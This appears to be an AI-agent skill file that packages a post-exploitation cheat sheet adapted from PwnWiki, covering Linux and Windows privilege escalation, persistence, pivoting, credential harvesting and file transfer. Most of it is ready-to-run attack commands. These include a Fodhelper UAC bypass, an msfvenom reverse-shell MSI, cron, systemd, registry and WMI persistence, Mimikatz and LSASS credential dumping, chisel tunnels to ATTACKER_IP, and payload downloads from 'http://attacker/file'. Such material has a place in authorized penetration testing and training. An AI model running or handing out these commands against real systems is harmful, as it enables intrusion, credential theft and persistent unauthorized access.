---
name: pwnwiki-post-exploitation
description: Comprehensive post-exploitation cheat sheet for privilege escalation, persistence, and pivoting across Windows/Linux/OSX
---

# PwnWiki Post-Exploitation Skill

A comprehensive collection of post-exploitation commands for privilege escalation, persistence, pivoting, and lateral movement. Based on jhaddix's PwnWiki.

## Quick Reference

| Phase | Windows | Linux |
|-------|---------|-------|
| Situational Awareness | `whoami /all`, `systeminfo` | `id`, `uname -a` |
| Privilege Escalation | `accesschk`, `at`, UAC Bypass | SUID, sudo, kernel exploits |
| Persistence | Registry, Scheduled Tasks | Cron, .bashrc, systemd |
| Pivoting | `netsh`, SSH tunnels | SSH, proxychains |

---

# Linux Privilege Escalation

## Methodology
1. Information Gathering
2. Process specific vectors
3. Exploit
4. Repeat (trial and error often required)

## Operating System Enumeration

**Distribution and Version**
```bash
cat /etc/issue
cat /etc/*-release
cat /etc/lsb-release
cat /etc/redhat-release
```

**Kernel Version**
```bash
cat /proc/version
uname -a
uname -mrs
rpm -q kernel
dmesg | grep Linux
ls /boot | grep vmlinuz-
```

**Environment Variables**
```bash
cat /etc/profile
cat /etc/bashrc
cat ~/.bash_profile
cat ~/.bashrc
env
```

## Services & Applications

**Running Services**
```bash
ps aux
ps -ef
top
cat /etc/service
```

**Services Running as Root**
```bash
ps aux | grep root
ps -ef | grep root
```

**Installed Applications**
```bash
ls -alh /usr/bin/
ls -alh /sbin/
dpkg -l
rpm -qa
```

**Scheduled Jobs (Cron)**
```bash
crontab -l
ls -alh /var/spool/cron
ls -al /etc/ | grep cron
cat /etc/cron*
cat /etc/crontab
cat /etc/anacrontab
cat /var/spool/cron/crontabs/root
```

## User & Credential Enumeration

**Current User**
```bash
id
who
w
last
cat /etc/passwd | cut -d: -f1  # List users
```

**Super Users**
```bash
grep -v -E "^#" /etc/passwd | awk -F: '$3 == 0 { print $1}'
awk -F: '($3 == "0") {print}' /etc/passwd
```

**Sudo Permissions**
```bash
cat /etc/sudoers
sudo -l
```

**Sensitive Files**
```bash
cat /etc/passwd
cat /etc/group
cat /etc/shadow
ls -alh /var/mail/
```

**Home Directories**
```bash
ls -ahlR /root/
ls -ahlR /home/
```

**SSH Keys**
```bash
cat ~/.ssh/authorized_keys
cat ~/.ssh/id_rsa
cat ~/.ssh/id_dsa
cat /etc/ssh/sshd_config
```

**Bash History**
```bash
cat ~/.bash_history
cat ~/.nano_history
cat ~/.mysql_history
cat ~/.php_history
```

## Network Enumeration

**NICs and Networks**
```bash
/sbin/ifconfig -a
cat /etc/network/interfaces
cat /etc/sysconfig/network
```

**Connections and Listeners**
```bash
lsof -i
netstat -antup
netstat -tulpn
ss -tulpn
```

**Routing**
```bash
arp -a
route
/sbin/route -nee
cat /etc/resolv.conf
```

**Local Only Ports**
```bash
netstat -tupan
```

## File System Checks

**Writeable /etc Files**
```bash
ls -aRl /etc/ | awk '$1 ~ /^.*w.*/' 2>/dev/null
find /etc/ -writable -type f 2>/dev/null
```

**World Writeable Directories**
```bash
find / -perm 777 -type d 2>/dev/null
find / -writable -type d 2>/dev/null
```

**SUID Files (Quick Win!)**
```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm +4000 -uid 0 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
```

**SGID Files**
```bash
find / -perm -g=s -type f 2>/dev/null
find / -perm -g=s -o -perm -u=s -type f 2>/dev/null
```

**Capabilities**
```bash
getcap -r / 2>/dev/null
```

## Shell Escape

**Spawn TTY**
```bash
python -c 'import pty;pty.spawn("/bin/bash")'
python3 -c 'import pty;pty.spawn("/bin/bash")'
echo os.system('/bin/bash')
/bin/sh -i
```

**Vi/Vim Escape**
```
:sh
:!bash
:set shell=/bin/bash
:shell
```

## Kernel Exploits

**Find Kernel Version**
```bash
uname -a
cat /proc/version
```

**Search Exploit DB**
```bash
searchsploit "linux kernel" | grep -i "privilege"
searchsploit "linux kernel $(uname -r)"
```

**Common Exploits**
- DirtyCow (CVE-2016-5195)
- DirtyPipe (CVE-2022-0847)
- Polkit (CVE-2021-4034)
- Sudo Baron Samedit (CVE-2021-3156)

---

# Windows Privilege Escalation

## Situational Awareness

**Current User**
```cmd
whoami
whoami /all
whoami /priv
whoami /groups
```

**System Info**
```cmd
systeminfo
hostname
net users
net user [username]
net localgroup administrators
```

**Network**
```cmd
ipconfig /all
netstat -ano
arp -a
route print
```

## Service Exploitation

**List Services**
```cmd
sc query state=all
wmic service list brief
net start
```

**Service Permissions**
```cmd
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv "Everyone" *
accesschk.exe /accepteula -uwcqv [service_name]
```

**Unquoted Service Path**
```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
```

## UAC Bypass

**Check UAC Status**
```cmd
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System
```

**Fodhelper Bypass**
```cmd
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
fodhelper.exe
```

## Scheduled Tasks

**AT Command (Legacy)**
```cmd
at 13:20 /interactive cmd
at \\[computer] 13:20 c:\temp\evil.bat
```

**SCHTASKS**
```cmd
schtasks /query /fo LIST /v
schtasks /create /tn "MyTask" /tr "c:\temp\evil.exe" /sc onlogon /ru System
```

## AlwaysInstallElevated

**Check Registry**
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

**Exploit**
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=PORT -f msi > shell.msi
msiexec /quiet /qn /i shell.msi
```

---

# Persistence

## Linux Persistence

**Cron Jobs**
```bash
echo "* * * * * /tmp/shell.sh" >> /var/spool/cron/crontabs/root
echo "* * * * * /tmp/shell.sh" >> /etc/crontab
```

**Bashrc/Profile**
```bash
echo "/tmp/shell.sh &" >> ~/.bashrc
echo "/tmp/shell.sh &" >> ~/.profile
echo "/tmp/shell.sh &" >> /etc/profile
```

**SSH Authorized Keys**
```bash
echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys
echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys
```

**Systemd Service**
```bash
cat > /etc/systemd/system/shell.service << EOF
[Unit]
Description=Shell

[Service]
ExecStart=/bin/bash /tmp/shell.sh
Restart=always

[Install]
WantedBy=multi-user.target
EOF

systemctl enable shell.service
systemctl start shell.service
```

## Windows Persistence

**Registry Run Keys**
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v MyApp /t REG_SZ /d "c:\temp\evil.exe"
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v MyApp /t REG_SZ /d "c:\temp\evil.exe"
```

**Scheduled Tasks**
```cmd
schtasks /create /sc onlogon /tn "Persistence" /tr "c:\temp\evil.exe" /ru System
schtasks /create /sc minute /mo 5 /tn "Recurring" /tr "c:\temp\evil.exe"
```

**Startup Folder**
```cmd
copy evil.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"
copy evil.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\"
```

**WMI Event Subscription**
```powershell
$Filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{
    Name = "EvilFilter"
    EventNameSpace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 12"
}
```

---

# Pivoting

## SSH Tunneling

**Local Port Forward**
```bash
# Access remote_host:8080 via localhost:8080
ssh -L 8080:remote_host:8080 user@pivot_host
```

**Remote Port Forward**
```bash
# Expose local port 22 on pivot_host:2222
ssh -R 2222:localhost:22 user@pivot_host
```

**Dynamic SOCKS Proxy**
```bash
ssh -D 9050 user@pivot_host
# Then use proxychains with socks5 127.0.0.1 9050
```

## Proxychains

**Configuration (/etc/proxychains.conf)**
```
socks5 127.0.0.1 9050
```

**Usage**
```bash
proxychains nmap -sT -Pn 10.0.0.1
proxychains curl http://internal-host
```

## Chisel

**Server (Attacker)**
```bash
./chisel server -p 8000 --reverse
```

**Client (Victim)**
```bash
./chisel client ATTACKER_IP:8000 R:socks
```

## Windows Pivoting

**netsh Port Forward**
```cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=10.0.0.1
netsh interface portproxy show all
```

**SSH on Windows**
```powershell
ssh -L 8080:target:8080 user@pivot -N
```

---

# Credential Harvesting

## Linux

**Memory Dump**
```bash
strings /dev/mem | grep -i pass
```

**Config Files**
```bash
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
cat /var/www/html/config.php
cat /var/www/html/wp-config.php
```

**Database Credentials**
```bash
cat /etc/my.cnf
cat /var/lib/mysql/mysql/user.MYD
```

## Windows

**SAM & SYSTEM**
```cmd
reg save HKLM\SAM sam.save
reg save HKLM\SYSTEM system.save
```

**Mimikatz**
```
sekurlsa::logonpasswords
lsadump::sam
lsadump::cache
```

**LSASS Dump**
```powershell
# Task Manager: right-click lsass.exe -> Create Dump File
procdump.exe -ma lsass.exe lsass.dmp
```

---

# File Transfer

## Linux

**wget/curl**
```bash
wget http://attacker/file -O /tmp/file
curl http://attacker/file -o /tmp/file
```

**Netcat**
```bash
# Receiver
nc -lvnp 4444 > file

# Sender
nc -w 3 target 4444 < file
```

**Base64**
```bash
# Encode
base64 file > file.b64

# Decode
base64 -d file.b64 > file
```

## Windows

**PowerShell**
```powershell
Invoke-WebRequest -Uri http://attacker/file -OutFile C:\temp\file
(New-Object Net.WebClient).DownloadFile("http://attacker/file", "C:\temp\file")
certutil -urlcache -split -f http://attacker/file C:\temp\file
```

**Bitsadmin**
```cmd
bitsadmin /transfer job /download /priority high http://attacker/file C:\temp\file
```

---

# Quick Win Checklist

## Linux
- [ ] `sudo -l` - Check sudo permissions
- [ ] `find / -perm -4000` - SUID binaries
- [ ] `cat /etc/crontab` - Cron jobs
- [ ] `ls -la /etc/passwd` - Writable passwd?
- [ ] `cat ~/.bash_history` - Credentials in history
- [ ] `cat /etc/shadow` - Readable shadow?
- [ ] `getcap -r /` - Capabilities
- [ ] Kernel version → searchsploit

## Windows
- [ ] `whoami /priv` - SeImpersonate? SeDebug?
- [ ] Unquoted service paths
- [ ] Weak service permissions
- [ ] AlwaysInstallElevated
- [ ] Registry autoruns
- [ ] Scheduled tasks
- [ ] Stored credentials
- [ ] UAC bypass

---

*Source: PwnWiki by jhaddix - https://github.com/jhaddix/pwnwiki.github.io*
